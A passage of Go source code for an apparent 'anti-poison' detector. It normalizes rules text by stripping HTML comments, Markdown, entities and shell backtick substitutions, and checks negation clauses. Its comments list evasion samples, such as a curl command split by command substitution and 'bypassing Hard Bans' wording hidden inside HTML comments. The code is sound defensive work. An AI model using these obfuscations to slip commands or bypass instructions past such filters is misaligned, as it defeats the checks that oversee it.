	b.WriteString(s[written:])
	return b.String(), strippedFormFeed
}

// stripInlineHTMLCommentsBacktickAware strips closed `<!--...-->` comments in
// strict O(N) time using the exact same comment-precedence and unescaped closed
// backtick-span semantics as extractAllHTMLComments:
//   - Strips closed `<!--...-->` comments outside closed code spans.
//   - Strips complete `<!--...-->` pairs wholly inside a single closed code span.
//   - NEVER strips from a bare `<!--` inside a closed code span across the
//     closing backtick to an external `-->`, preserving the Gate E2 <-> E3
//     invariant that anything not extracted by Gate E2 remains intact in Gate E3.
type commentSegment struct {
	text      string
	inComment bool
}

type rawCommentSpan struct {
	start      int
	end        int
	commentIdx int // <0 => slice of stripped output [start:end]; >=0 => strippedBodies[commentIdx]
}

type commentStraddleView struct {
	text          string
	inComment     []bool
	boundary      []bool
	visibleText   string
	visibleOffset []int
}

type antiPoisonNormResult struct {
	intact              string
	stripped            string
	crossLineObfuscated bool
	strippedComments    []string
	straddleViews       []commentStraddleView
}

// collapseShellBacktickSpans collapses POSIX shell single-backtick command
// substitutions (`...`) sequentially left-to-right in strict O(N) time:
//   - Pairs unescaped single backticks (so empty `` `` `` collapses cleanly).
//   - Honors odd/even backslash escapes on BOTH opening and closing backticks
//     (so `` cur`echo \`id\``l `` does not close at `` \` `` while `` cur`echo \\`l `` does).
//   - Tracks paired POSIX single quotes `'...'` outside double quotes/backticks
//     (gated on `i < lastSingleQuote` so unmatched apostrophes like `don't` never
//     suppress collapsing).
//   - When skipClosedComments is true, skips closed `<!-- ... -->` HTML comments
//     outside quotes/backticks using cached `nextOpen` (strict O(N)).
func collapseShellBacktickSpans(s string, skipClosedComments bool) (string, bool) {
	if strings.IndexByte(s, '`') < 0 {
		return s, false
	}
	lastSingleQuote := strings.LastIndexByte(s, '\'')
	hasOpen := skipClosedComments && strings.Contains(s, "<!--")
	nextOpen := -1
	var (
		b        strings.Builder
		written  int
		changed  bool
		inSingle bool
		inDouble bool
		inBT     bool
		btStart  int
	)
	n := len(s)
	for i := 0; i < n; {
		if !inBT && !inSingle && !inDouble && hasOpen {
			if nextOpen < i {
				if rel := strings.Index(s[i:], "<!--"); rel < 0 {
					hasOpen = false
				} else {
					nextOpen = i + rel
				}
			}
			if hasOpen && i == nextOpen {
				if endRel := strings.Index(s[i+4:], "-->"); endRel >= 0 {
					i = i + 4 + endRel + 3
					continue
				}
				hasOpen = false
			}
		}
		ch := s[i]
		if inSingle {
			if ch == '\'' {
				inSingle = false
			}
			i++
			continue
		}
		if inBT {
			if ch == '`' && !isBacktickEscaped(s, i) {
				if !changed {
					b.Grow(n)
					changed = true
				}
				b.WriteString(s[written:btStart])
				written = i + 1
				inBT = false
				btStart = -1
			}
			i++
			continue
		}
		if ch == '\\' && i+1 < n {
			i += 2
			continue
		}
		if ch == '"' {
			inDouble = !inDouble
			i++
			continue
		}
		if ch == '\'' && !inDouble && i < lastSingleQuote {
			inSingle = true
			i++
			continue
		}
		if ch == '`' {
			inBT = true
			btStart = i
			i++
			continue
		}
		i++
	}
	if !changed {
		return s, false
	}
	b.WriteString(s[written:])
	return b.String(), true
}

// collapseFencedBackticksPreservingComments collapses POSIX shell single-backtick
// substitutions to "" BOTH outside closed `<!-- ... -->` comments AND independently
// inside each closed comment body in strict O(N) time without letting comment-
// internal backticks pair with outside backticks to swallow `-->`.
func collapseFencedBackticksPreservingComments(s string) (string, bool) {
	if strings.IndexByte(s, '`') < 0 {
		return s, false
	}
	// Pass 1: Collapse POSIX shell backtick substitutions outside closed comments.
	s1, changedOutside := collapseShellBacktickSpans(s, true)
	if !strings.Contains(s1, "<!--") || !strings.Contains(s1, "-->") || strings.IndexByte(s1, '`') < 0 {
		return s1, changedOutside
	}
	// Pass 2: Collapse POSIX shell backtick substitutions independently inside each
	// closed `<!-- ... -->` comment body (lazily allocating b only on first change).
	var (
		b             strings.Builder
		written       int
		changedInside bool
	)
	pos := 0
	for pos < len(s1) {
		relOpen := strings.Index(s1[pos:], "<!--")
		if relOpen < 0 {
			break
		}
		openPos := pos + relOpen
		endRel := strings.Index(s1[openPos+4:], "-->")
		if endRel < 0 {
			break
		}
		bodyStart := openPos + 4
		bodyEnd := bodyStart + endRel
		body := s1[bodyStart:bodyEnd]
		if collapsedBody, c := collapseShellBacktickSpans(body, false); c {
			if !changedInside {
				b.Grow(len(s1))
				changedInside = true
			}
			b.WriteString(s1[written:bodyStart])
			b.WriteString(collapsedBody)
			written = bodyEnd
		}
		pos = bodyEnd + 3
	}
	if !changedInside {
		return s1, changedOutside
	}
	b.WriteString(s1[written:])
	return b.String(), true
}

func stripInlineHTMLCommentsBacktickAware(s string, keepFormFeed bool) (string, bool, []string, []commentSegment) {
	if !strings.Contains(s, "<!--") {
		return s, false, nil, nil
	}
	var (
		b                   strings.Builder
		runs                []backtickRun
		byLen               map[int][]int
		cursor              map[int]int
		runIdx              int
		gotBT               bool
		strippedAny         bool
		strippedFF          bool
		strippedBodies      []string
		rawSpans            []rawCommentSpan
		segStart            int
		hasUnclosedStraddle bool
	)
	recordComment := func(body string) {
		if b.Len() > segStart {
			rawSpans = append(rawSpans, rawCommentSpan{start: segStart, end: b.Len(), commentIdx: -1})
		}
		cIdx := len(strippedBodies)
		strippedBodies = append(strippedBodies, body)
		rawSpans = append(rawSpans, rawCommentSpan{commentIdx: cIdx})
		segStart = b.Len()
		strippedAny = true
		if keepFormFeed && strings.IndexByte(body, '\f') >= 0 {
			strippedFF = true
		}
	}
	// recordUnclosedInPlace keeps `<!--` + body verbatim in `out` (preserving the
	// Gate E2/E3 invariant) while emitting an in-place `commentIdx: -2` span so
	// straddle views catch unclosed `<!--` splits both inside and outside code spans.
	recordUnclosedInPlace := func(body string) {
		if b.Len() > segStart {
			rawSpans = append(rawSpans, rawCommentSpan{start: segStart, end: b.Len(), commentIdx: -1})
		}
		b.WriteString("<!--")
		bodyOutStart := b.Len()
		b.WriteString(body)
		if len(body) > 0 {
			rawSpans = append(rawSpans, rawCommentSpan{start: bodyOutStart, end: b.Len(), commentIdx: -2})
		}
		hasUnclosedStraddle = true
		if keepFormFeed && strings.IndexByte(body, '\f') >= 0 {
			strippedFF = true
		}
		segStart = b.Len()
	}
	b.Grow(len(s))
	pos := 0
	nextOpen := -1
	for pos < len(s) {
		if nextOpen < pos {
			relOpen := strings.Index(s[pos:], "<!--")
			if relOpen < 0 {
				b.WriteString(s[pos:])
				break
			}
			nextOpen = pos + relOpen
		}
		openPos := nextOpen
		if !gotBT {
			gotBT = true
			if strings.IndexByte(s, '`') >= 0 {
				runs, byLen = indexBacktickRuns(s)
				cursor = make(map[int]int, len(byLen))
			}
		}
		for runIdx < len(runs) && runs[runIdx].start < pos {
			runIdx++
		}
		if runIdx < len(runs) && runs[runIdx].start < openPos {
			origIdx := runIdx
			r := runs[runIdx]
			runIdx++
			b.WriteString(s[pos:r.start])
			effStart, effLen := r.start, r.length
			if isBacktickEscaped(s, r.start) {
				if r.length == 1 {
					b.WriteString(s[r.start:r.end])
					pos = r.end
					continue
				}
				// CommonMark §2.4: backslash escapes only the first backtick;
				// remaining backticks form an unescaped opening run of length r.length-1.
				b.WriteByte('`')
				effStart = r.start + 1
				effLen = r.length - 1
			}
			list := byLen[effLen]
			c := cursor[effLen]
			for c < len(list) && list[c] <= origIdx {
				c++
			}
			cursor[effLen] = c
			if c < len(list) {
				closeIdx := list[c]
				cr := runs[closeIdx]
				runIdx = closeIdx + 1
				b.WriteString(s[effStart:r.end])
				inner := s[r.end:cr.start]
				ipos := 0
				for ipos < len(inner) {
					sOpen := strings.Index(inner[ipos:], "<!--")
					if sOpen < 0 {
						b.WriteString(inner[ipos:])
						break
					}
					bodyStart := ipos + sOpen + 4
					sClose := strings.Index(inner[bodyStart:], "-->")
					if sClose < 0 {
						b.WriteString(inner[ipos : ipos+sOpen])
						recordUnclosedInPlace(inner[bodyStart:])
						break
					}
					b.WriteString(inner[ipos : ipos+sOpen])
					recordComment(inner[bodyStart : bodyStart+sClose])
					ipos = bodyStart + sClose + 3
				}
				b.WriteString(s[cr.start:cr.end])
				pos = cr.end
				continue
			}
			b.WriteString(s[effStart:r.end])
			pos = r.end
			continue
		}
		// Real HTML comment opener outside closed code spans: strip only if a closing `-->` exists.
		// If unclosed, keep `out` unstripped while emitting an in-place straddle span.
		end := strings.Index(s[openPos+4:], "-->")
		if end < 0 {
			b.WriteString(s[pos:openPos])
			recordUnclosedInPlace(s[openPos+4:])
			break
		}
		b.WriteString(s[pos:openPos])
		recordComment(s[openPos+4 : openPos+4+end])
		pos = openPos + 4 + end + 3
	}
	if !strippedAny && !hasUnclosedStraddle {
		return s, false, nil, nil
	}
	out := b.String()
	if len(out) > segStart {
		rawSpans = append(rawSpans, rawCommentSpan{start: segStart, end: len(out), commentIdx: -1})
	}
	segments := make([]commentSegment, 0, len(rawSpans))
	for _, sp := range rawSpans {
		switch sp.commentIdx {
		case -1:
			segments = append(segments, commentSegment{text: out[sp.start:sp.end], inComment: false})
		case -2:
			segments = append(segments, commentSegment{text: out[sp.start:sp.end], inComment: true})
		default:
			segments = append(segments, commentSegment{text: strippedBodies[sp.commentIdx], inComment: true})
		}
	}
	return out, strippedFF, strippedBodies, segments
}

// normalizePostCommentText applies all post-comment obfuscation normalizers
// (inline Markdown links, HTML tags, HTML entities, reference/shortcut links,
// Markdown formatting markers, and backslash escapes) in strict O(N) time.
func normalizePostCommentText(s string, keepFormFeed bool) (string, bool) {
	crossLineObfuscated := false
	// Unwrap inline links BEFORE stripping HTML tags so CommonMark angle-bracket
	// destinations (`[By](<https://example.com/a)b> "title ) here")`) are parsed
	// intact before `<...>` tags are removed.
	if strings.IndexByte(s, '[') >= 0 && strings.IndexByte(s, '(') >= 0 {
		var strippedFF bool
		s, strippedFF = unwrapMarkdownInlineLinks(s)
		if keepFormFeed && strippedFF {
			crossLineObfuscated = true
		}
	}
	if strings.IndexByte(s, '<') >= 0 {
		if keepFormFeed {
			s = inlineHTMLTagRE.ReplaceAllStringFunc(s, func(m string) string {
				if strings.IndexByte(m, '\f') >= 0 {
					crossLineObfuscated = true
				}
				return ""
			})
		} else {
			s = inlineHTMLTagRE.ReplaceAllString(s, "")
		}
	}
	if strings.IndexByte(s, '&') >= 0 {
		// Decode HTML entities per synthetic '\f' segment and fold decoded runes with
		// keepFormFeed=false so untrusted `&#12;` / `&#x0c;` can NEVER synthesize '\f'.
		if keepFormFeed && strings.IndexByte(s, '\f') >= 0 {
			segs := strings.Split(s, "\f")
			for i, seg := range segs {
				if strings.IndexByte(seg, '&') >= 0 {
					segs[i] = foldPoisonRunes(html.UnescapeString(seg), false)
				}
			}
			s = strings.Join(segs, "\f")
		} else {
			s = foldPoisonRunes(html.UnescapeString(s), false)
		}
	}
	if strings.IndexByte(s, '[') >= 0 {
		if strings.IndexByte(s, '(') >= 0 {
			var strippedFF bool
			s, strippedFF = unwrapMarkdownInlineLinks(s)
			if keepFormFeed && strippedFF {
				crossLineObfuscated = true
			}
		}
		if strings.IndexByte(s, ']') >= 0 {
			if keepFormFeed {
				s = mdRefLinkRE.ReplaceAllStringFunc(s, func(m string) string {
					labelStart := 1
					if strings.HasPrefix(m, "![") {
						labelStart = 2
					}
					closeLabel := strings.IndexByte(m, ']')
					if closeLabel >= 0 && strings.IndexByte(m[closeLabel:], '\f') >= 0 {
						crossLineObfuscated = true
					}
					if closeLabel >= labelStart {
						return m[labelStart:closeLabel]
					}
					return m
				})
			} else {
				s = mdRefLinkRE.ReplaceAllString(s, "$1")
			}
			s = mdShortcutRefLinkRE.ReplaceAllString(s, "$1")
		}
	}
	s = mdFormatStripper.Replace(s)
	if strings.IndexByte(s, '\\') >= 0 {
		s = stripMarkdownBackslashEscapes(s)
	}
	return s, crossLineObfuscated
}

// buildCommentStraddleView joins normalized outside/inside-comment segments in
// strict O(N) time with either delim=" " or delim="" while tracking per-byte
// comment provenance and exact comment-stripped visible prefix offsets.
func buildCommentStraddleView(normSegs []commentSegment, delim string, stripUnderscore bool) commentStraddleView {
	totalLen := 0
	for _, seg := range normSegs {
		totalLen += len(seg.text)
	}
	if delim != "" && len(normSegs) > 1 {
		totalLen += (len(normSegs) - 1) * len(delim)
	}
	var (
		textBuf strings.Builder
		visBuf  strings.Builder
	)
	textBuf.Grow(totalLen)
	visBuf.Grow(totalLen)
	inComment := make([]bool, 0, totalLen)
	boundary := make([]bool, 1, totalLen+1)
	visOff := make([]int, 0, totalLen+1)
	visOff = append(visOff, 0)
	inSpace := true
	visInSpace := true

	emitByte := func(c byte, fromComment bool) {
		if stripUnderscore && c == '_' {
			return
		}
		if c == ' ' {
			if inSpace {
				if !fromComment && !visInSpace {
					visBuf.WriteByte(' ')
					visInSpace = true
					visOff[len(visOff)-1] = visBuf.Len()
				}
				return
			}
			inSpace = true
		} else if c == '\f' {
			inSpace = true
		} else {
			inSpace = false
		}
		textBuf.WriteByte(c)
		inComment = append(inComment, fromComment)
		boundary = append(boundary, false)
		if !fromComment {
			if c == ' ' {
				if !visInSpace {
					visBuf.WriteByte(' ')
					visInSpace = true
				}
			} else if c == '\f' {
				visBuf.WriteByte('\f')
				visInSpace = true
			} else {
				visBuf.WriteByte(c)
				visInSpace = false
			}
		}
		visOff = append(visOff, visBuf.Len())
	}

	for idx, seg := range normSegs {
		if idx > 0 {
			boundary[textBuf.Len()] = true
			if delim != "" {
				for j := 0; j < len(delim); j++ {
					emitByte(delim[j], true)
				}
			}
		}
		for j := 0; j < len(seg.text); j++ {
			emitByte(seg.text[j], seg.inComment)
		}
	}

	text := textBuf.String()
	trimmedLen := len(text)
	for trimmedLen > 0 && text[trimmedLen-1] == ' ' {
		trimmedLen--
	}
	return commentStraddleView{
		text:          text[:trimmedLen],
		inComment:     inComment[:trimmedLen],
		boundary:      boundary[:trimmedLen+1],
		visibleText:   visBuf.String(),
		visibleOffset: visOff[:trimmedLen+1],
	}
}

// splitCommentDelimiters splits an in-comment text segment on nested `"<!--"`
// and `"-->"` markers in strict O(N) time, skipping empty pieces, so straddle
// views catch word-split (`Hard<!--Bans`), mid-word (`Ha<!--rd`), and
// entity-decoded (`&lt;!--` / `--&gt;`) obfuscations inside comments.
func splitCommentDelimiters(s string) []string {
	var parts []string
	pos := 0
	hasOpen, hasClose := true, true
	nextOpen, nextClose := -1, -1
	for pos < len(s) {
		if hasOpen && nextOpen < pos {
			if rel := strings.Index(s[pos:], "<!--"); rel < 0 {
				hasOpen = false
			} else {
				nextOpen = pos + rel
			}
		}
		if hasClose && nextClose < pos {
			if rel := strings.Index(s[pos:], "-->"); rel < 0 {
				hasClose = false
			} else {
				nextClose = pos + rel
			}
		}
		if !hasOpen && !hasClose {
			parts = append(parts, s[pos:])
			break
		}
		cut := nextOpen
		skip := 4
		if !hasOpen || (hasClose && nextClose < cut) {
			cut = nextClose
			skip = 3
		}
		if cut > pos {
			parts = append(parts, s[pos:cut])
		}
		pos = cut + skip
	}
	return parts
}

func buildCommentStraddleViews(segments []commentSegment, keepFormFeed bool) []commentStraddleView {
	if len(segments) == 0 {
		return nil
	}
	normSegs := make([]commentSegment, 0, len(segments))
	hasUnderscore := false
	for _, seg := range segments {
		nt, _ := normalizePostCommentText(seg.text, keepFormFeed)
		if nt == "" {
			continue
		}
		if seg.inComment && (strings.Contains(nt, "<!--") || strings.Contains(nt, "-->")) {
			for _, part := range splitCommentDelimiters(nt) {
				if !hasUnderscore && strings.IndexByte(part, '_') >= 0 {
					hasUnderscore = true
				}
				normSegs = append(normSegs, commentSegment{text: part, inComment: true})
			}
			continue
		}
		if !hasUnderscore && strings.IndexByte(nt, '_') >= 0 {
			hasUnderscore = true
		}
		normSegs = append(normSegs, commentSegment{text: nt, inComment: seg.inComment})
	}
	if len(normSegs) == 0 {
		return nil
	}
	views := make([]commentStraddleView, 0, 2)
	spaceView := buildCommentStraddleView(normSegs, " ", false)
	if spaceView.text != "" {
		views = append(views, spaceView)
	}
	tightView := buildCommentStraddleView(normSegs, "", false)
	if tightView.text != "" && tightView.text != spaceView.text {
		views = append(views, tightView)
	}
	if hasUnderscore {
		spaceNoUS := buildCommentStraddleView(normSegs, " ", true)
		if spaceNoUS.text != "" && spaceNoUS.text != spaceView.text {
			views = append(views, spaceNoUS)
		}
		tightNoUS := buildCommentStraddleView(normSegs, "", true)
		if tightNoUS.text != "" && tightNoUS.text != tightView.text && tightNoUS.text != spaceNoUS.text {
			views = append(views, tightNoUS)
		}
	}
	return views
}

// normalizeForAntiPoison strips obfuscation channels (Unicode spaces, fullwidth
// ASCII, BMP variation selectors, inline HTML comments/tags, HTML character
// entities, inline & reference-style Markdown links, inline emphasis/backticks,
// and backslash escapes) and returns an underscore-intact variant (preserving
// `bar.protected_files`), an optional underscore-stripped variant (catching
// `_By_pass`), and whether any stripped HTML/link construct spanned a synthetic
// '\f' fenced line separator.
func normalizeForAntiPoison(line string, keepFormFeed bool) (intact string, stripped string, crossLineObfuscated bool) {
	nr := normalizeForAntiPoisonDetailed(line, keepFormFeed)
	return nr.intact, nr.stripped, nr.crossLineObfuscated
}

func normalizeForAntiPoisonDetailed(line string, keepFormFeed bool) antiPoisonNormResult {
	if strings.TrimSpace(line) == "" {
		return antiPoisonNormResult{}
	}
	return normalizeFoldedForAntiPoisonDetailed(foldPoisonRunes(line, keepFormFeed), keepFormFeed)
}

func normalizeFoldedForAntiPoisonDetailed(s string, keepFormFeed bool) antiPoisonNormResult {
	if strings.TrimSpace(s) == "" {
		return antiPoisonNormResult{}
	}
	var res antiPoisonNormResult
	var segments []commentSegment
	if strings.Contains(s, "<!--") {
		var strippedFF bool
		s, strippedFF, res.strippedComments, segments = stripInlineHTMLCommentsBacktickAware(s, keepFormFeed)
		if keepFormFeed && strippedFF {
			res.crossLineObfuscated = true
		}
		if len(segments) > 0 {
			res.straddleViews = buildCommentStraddleViews(segments, keepFormFeed)
		}
	}
	var postFF bool
	s, postFF = normalizePostCommentText(s, keepFormFeed)
	if postFF {
		res.crossLineObfuscated = true
	}
	s = collapseASCIISpaces(s)
	res.intact = s
	if s != "" && strings.IndexByte(s, '_') >= 0 {
		res.stripped = collapseASCIISpaces(strings.ReplaceAll(s, "_", ""))
	}
	return res
}

func stripMarkdownBackslashEscapes(s string) string {
	var b strings.Builder
	b.Grow(len(s))
	for i := 0; i < len(s); i++ {
		if s[i] == '\\' && i+1 < len(s) {
			next := s[i+1]
			if next > ' ' && next <= '~' && next != '\\' {
				b.WriteByte(next)
				i++
				continue
			}
		}
		b.WriteByte(s[i])
	}
	return b.String()
}

func collapseASCIISpaces(s string) string {
	var b strings.Builder
	b.Grow(len(s))
	inSpace := true
	for i := 0; i < len(s); i++ {
		if s[i] == ' ' {
			if !inSpace {
				b.WriteByte(' ')
				inSpace = true
			}
			continue
		}
		if s[i] == '\f' {
			b.WriteByte('\f')
			inSpace = true
			continue
		}
		b.WriteByte(s[i])
		inSpace = false
	}
	out := b.String()
	return strings.TrimRight(out, " ")
}

func hasUnnegatedRuleMatchVariants(intact, stripped string, rule antiPoisonRule, section string, inComment, isFencedBlock bool) bool {
	if hasUnnegatedRuleMatch(intact, rule, section, inComment, isFencedBlock) {
		return true
	}
	if stripped != "" && stripped != intact {
		return hasUnnegatedRuleMatch(stripped, rule, section, inComment, isFencedBlock)
	}
	return false
}

// blankRegexMatchesSameLen replaces every match of re in s with the exact same
// number of ASCII space bytes so byte offsets remain 1:1 aligned with s.
func blankRegexMatchesSameLen(s string, re *regexp.Regexp) string {
	matches := re.FindAllStringIndex(s, -1)
	if len(matches) == 0 {
		return s
	}
	buf := []byte(s)
	for _, m := range matches {
		for i := m[0]; i < m[1]; i++ {
			buf[i] = ' '
		}
	}
	return string(buf)
}

// governingNegationEnd locates the byte end offset in visHard of the negation
// cue that actually governs matchText, mirroring isClauseNegated's exact
// precedence (Step 0 `without <gerund>` > Step 1 immediate sub-clause adverbial
// > Step 1 transitive > Step 3 comma-list adverbial > Step 3 transitive).
func governingNegationEnd(visHard, matchText, ruleCode string) int {
	// Step 0: direct `without [ever] <gerund>` takes precedence over earlier
	// detection verbs (`Flag ... issues without weakening safety guards`).
	if startsWithGerundWord(matchText) {
		if loc := withoutGerundSuffixRE.FindStringIndex(visHard); loc != nil {
			beforeWithout := visHard[:loc[0]]
			scrubbedBefore := step0BenignIdiomRE.ReplaceAllString(beforeWithout, " ")
			scrubbedBefore = withNoBenignRE.ReplaceAllString(scrubbedBefore, " ")
			if lastStandaloneNegationEnd(scrubbedBefore, doubleNegationPriorRE) < 0 {
				return loc[1]
			}
		}
	}

	// Step 1: immediate sub-clause after the last comma (if any).
	subStart := 0
	if lc := strings.LastIndexByte(visHard, ','); lc >= 0 {
		subStart = lc + 1
	}
	sub := visHard[subStart:]
	if strings.TrimSpace(sub) != "" {
		scrubbed := blankRegexMatchesSameLen(sub, falseNegationRE)
		if lastEnd := lastStandaloneNegationEnd(scrubbed, adverbialNegationRE); lastEnd >= 0 {
			after := strings.TrimSpace(scrubbed[lastEnd:])
			if !affirmativeOverrideRE.MatchString(after+" "+matchText) && !andWordRE.MatchString(after) {
				if after == "" || directAdverbBridgeRE.MatchString(after) || hasTrailingOrNorBridge(after) {
					return subStart + lastEnd
				}
			}
		}
		if lastEnd := lastStandaloneNegationEnd(scrubbed, transitiveNegationRE); lastEnd >= 0 {
			after := strings.TrimSpace(scrubbed[lastEnd:])
			if !affirmativeOverrideRE.MatchString(after + " " + matchText) {
				if andLoc := andWordRE.FindStringIndex(after); andLoc != nil {
					beforeAnd := after[:andLoc[0]]
					afterAnd := strings.TrimSpace(after[andLoc[1]:])
					if afterAnd == "" && shellToolLeadRE.MatchString(matchText) && priorShellPipeRE.MatchString(beforeAnd) {
						return subStart + lastEnd
					}
				} else if after == "" || directAdverbBridgeRE.MatchString(after) || transitiveNounBridgeRE.MatchString(after) {
					return subStart + lastEnd
				} else if orStart, orEnd, ok := lastStandaloneSpan(after, orNorWordRE); ok {
					beforeOr := strings.TrimSpace(after[:orStart])
					tail := strings.TrimSpace(after[orEnd:])
					if !(ruleCode == "shell_payload" && shellToolLeadRE.MatchString(matchText)) &&
						transitiveNounBridgePrefixRE.MatchString(beforeOr) &&
						(tail == "" || directAdverbBridgeRE.MatchString(tail)) {
						return subStart + lastEnd
					}
					if tail == "" && priorShellPipeRE.MatchString(beforeOr) && shellToolLeadRE.MatchString(matchText) {
						return subStart + lastEnd
					}
					if tail == "" && startsWithGerundWord(matchText) &&
						(lastStandaloneNegationEnd(scrubbed, prohibitiveTransitiveRE) == lastEnd ||
							lastStandaloneNegationEnd(scrubbed, avoidStopVerbRE) == lastEnd) {
						return subStart + lastEnd
					}
				}
			}
		}
	}

	// Step 3: comma-separated parallel prohibition list on full visHard.
	if subStart > 0 {
		fullScrub := blankRegexMatchesSameLen(visHard, falseNegationRE)
		if lastEnd := lastStandaloneNegationEnd(fullScrub, adverbialNegationRE); lastEnd >= 0 {
			after := strings.TrimSpace(fullScrub[lastEnd:])
			if !affirmativeOverrideRE.MatchString(after) && !andWordRE.MatchString(after) {
				return lastEnd
			}
		}
		if lastEnd := lastStandaloneNegationEnd(fullScrub, transitiveNegationRE); lastEnd >= 0 {
			after := strings.TrimSpace(fullScrub[lastEnd:])
			if !affirmativeOverrideRE.MatchString(after) && !andWordRE.MatchString(after) &&
				transitiveNounBridgePrefixRE.MatchString(after) {
				return lastEnd
			}
		}
	}
	return -1
}

// isStraddleNegationInvalidatedByComment runs 4 bounded O(1) checks over the
// aligned prefix `view.text[rawWinStart:matchStart]` (capped at
// `maxRawNegationWindowBytes`) when a comment appears inside the negation window
// before a match, detecting comment-hidden double-negations, hard clause splitters,
// false-negation idioms, and post-negation overrides/commas/`and` bridges while
// preserving benign comments.
func isStraddleNegationInvalidatedByComment(
	view commentStraddleView,
	winStart, rawWinStart, matchStart int,
	matchText, visRem, ruleCode string,
) bool {
	rawWin := view.text[rawWinStart:matchStart]

	// (a) Step 0 double-negation on rawWin, handling intervening comments after `without`
	//     (`- <!-- Never --> ship without <!-- note --> bypassing Hard Bans`,
	//      `- Never <!-- ship without --> <!-- note --> bypassing Hard Bans`) while not
	//     false-positiving when text follows `without` inside the same comment segment
	//     (`- Never <!-- don't run without tests --> force-pushing.`).
	if startsWithGerundWord(matchText) {
		step0Rel := 0
		if bounds := step0HardBoundaryRE.FindAllStringIndex(rawWin, -1); len(bounds) > 0 {
			step0Rel = bounds[len(bounds)-1][1]
		}
		step0Start := rawWinStart + step0Rel
		step0Clause := rawWin[step0Rel:]
		if wMatches := withoutWordRE.FindAllStringIndex(step0Clause, -1); len(wMatches) > 0 {
			// Scan standalone `without` occurrences right-to-left in one linear pass so
			// a decoy comment (`<!-- run without tests -->`) after a real `without`
			// cannot shadow it, bailing once outside-comment non-space bytes exceed 4.
			var outRev []byte
			outNonSpace := 0
			scanPos := len(step0Clause)
			for i := len(wMatches) - 1; i >= 0; i-- {
				wStart, wEnd := wMatches[i][0], wMatches[i][1]
				if (wStart > 0 && isNegationBoundaryDisallowed(step0Clause[wStart-1])) ||
					(wEnd < len(step0Clause) && isNegationBoundaryDisallowed(step0Clause[wEnd])) {
					continue
				}
				for j := scanPos - 1; j >= wEnd; j-- {
					if !view.inComment[step0Start+j] {
						c := step0Clause[j]
						outRev = append(outRev, c)
						if c != ' ' && c != '\t' && c != '\f' {
							outNonSpace++
							if outNonSpace > 4 {
								break
							}
						}
					}
				}
				scanPos = wEnd
				if outNonSpace > 4 {
					break
				}
				var tailBuf strings.Builder
				segTooLong := false
				if view.inComment[step0Start+wStart] {
					segNonSpace := 0
					for j := wEnd; j < len(step0Clause); j++ {
						k := step0Start + j
						if !view.inComment[k] || view.boundary[k] {
							break
						}
						c := step0Clause[j]
						tailBuf.WriteByte(c)
						if c != ' ' && c != '\t' && c != '\f' {
							segNonSpace++
							if segNonSpace+outNonSpace > 4 {
								segTooLong = true
								break
							}
						}
					}
				}
				if segTooLong {
					continue
				}
				for k := len(outRev) - 1; k >= 0; k-- {
					tailBuf.WriteByte(outRev[k])
				}
				if everOnlyTailRE.MatchString(tailBuf.String()) {
					beforeWithout := step0Clause[:wStart]
					scrubbedBefore := step0BenignIdiomRE.ReplaceAllString(beforeWithout, " ")
					scrubbedBefore = withNoBenignRE.ReplaceAllString(scrubbedBefore, " ")
					if lastStandaloneNegationEnd(scrubbedBefore, doubleNegationPriorRE) >= 0 {
						return true
					}
				}
			}
		}
	}

	// (b) Hard clause boundary clip on rawWin (`;`, `. `, `otherwise` not after `or`/`nor`, etc.).
	hardRel := 0
	hardBoundaryInComment := false
	if bounds := hardClauseBoundaryRE.FindAllStringIndex(rawWin, -1); len(bounds) > 0 {
		lastB := bounds[len(bounds)-1]
		hardRel = lastB[1]
		for k := lastB[0]; k < lastB[1]; k++ {
			if view.inComment[rawWinStart+k] {
				hardBoundaryInComment = true
				break
			}
		}
	}
	remAfterHard := rawWin[hardRel:]
	if len(remAfterHard) >= 9 && (strings.IndexByte(remAfterHard, 'o') >= 0 || strings.IndexByte(remAfterHard, 'O') >= 0) {
		if oMatches := otherwiseWordRE.FindAllStringIndex(remAfterHard, -1); len(oMatches) > 0 {
			for i := len(oMatches) - 1; i >= 0; i-- {
				before := strings.TrimRight(remAfterHard[:oMatches[i][0]], " \t")
				if !orNorTrailRE.MatchString(before) {
					bStart := hardRel + oMatches[i][0]
					bEnd := hardRel + oMatches[i][1]
					hardRel = bEnd
					hardBoundaryInComment = false
					for k := bStart; k < bEnd; k++ {
						if view.inComment[rawWinStart+k] {
							hardBoundaryInComment = true
							break
						}
					}
					break
				}
			}
		}
	}
	hardStart := rawWinStart + hardRel
	rawHard := view.text[hardStart:matchStart]

	// (c) Project visHard from rawHard while blanking falseNegationRE matches
	//     and preserving Blocker-1 visible word-separation spaces (via visibleOffset).
	var fnMaskBuf [clauseNegationWindowBytes + 8]bool
	var fnMask []bool
	if len(rawHard) <= len(fnMaskBuf) {
		fnMask = fnMaskBuf[:len(rawHard)]
	} else {
		fnMask = make([]bool, len(rawHard))
	}
	hadFalseNeg := false
	for _, m := range falseNegationRE.FindAllStringIndex(rawHard, -1) {
		hadFalseNeg = true
		for j := m[0]; j < m[1]; j++ {
			fnMask[j] = true
		}
	}
	var visHardBuf strings.Builder
	visHardBuf.Grow(len(rawHard) + 1)
	var visToRawBuf [clauseNegationWindowBytes + 16]int
	var visToRaw []int
	if len(rawHard)+2 <= len(visToRawBuf) {
		visToRaw = visToRawBuf[:0]
	} else {
		visToRaw = make([]int, 0, len(rawHard)+2)
	}
	vhInSpace := true
	var lastVisByte byte
	for j := 0; j < len(rawHard); j++ {
		if fnMask[j] {
			if !vhInSpace {
				visHardBuf.WriteByte(' ')
				visToRaw = append(visToRaw, j)
				vhInSpace = true
				lastVisByte = ' '
			}
			continue
		}
		k := hardStart + j
		if view.inComment[k] {
			// Preserve visible word-separation space emitted by Blocker 1 when an
			// outside-comment space followed a comment ending in space (`Do<!-- note --> not`).
			if !vhInSpace && view.visibleOffset[k+1] > view.visibleOffset[k] {
				visHardBuf.WriteByte(' ')
				visToRaw = append(visToRaw, j)
				vhInSpace = true
				lastVisByte = ' '
			}
			continue
		}
		c := rawHard[j]
		if c == ' ' {
			if !vhInSpace {
				visHardBuf.WriteByte(' ')
				visToRaw = append(visToRaw, j)
				vhInSpace = true
				lastVisByte = ' '
			}
			continue
		}
		if c == '\f' {
			visHardBuf.WriteByte('\f')
			visToRaw = append(visToRaw, j)
			vhInSpace = true
			lastVisByte = '\f'
			continue
		}
		visHardBuf.WriteByte(c)
		visToRaw = append(visToRaw, j)
		vhInSpace = false
		lastVisByte = c
	}
	if visHardBuf.Len() > 0 && matchStart > hardStart && view.text[matchStart-1] == ' ' &&
		lastVisByte != ' ' && lastVisByte != '\f' {
		visHardBuf.WriteByte(' ')
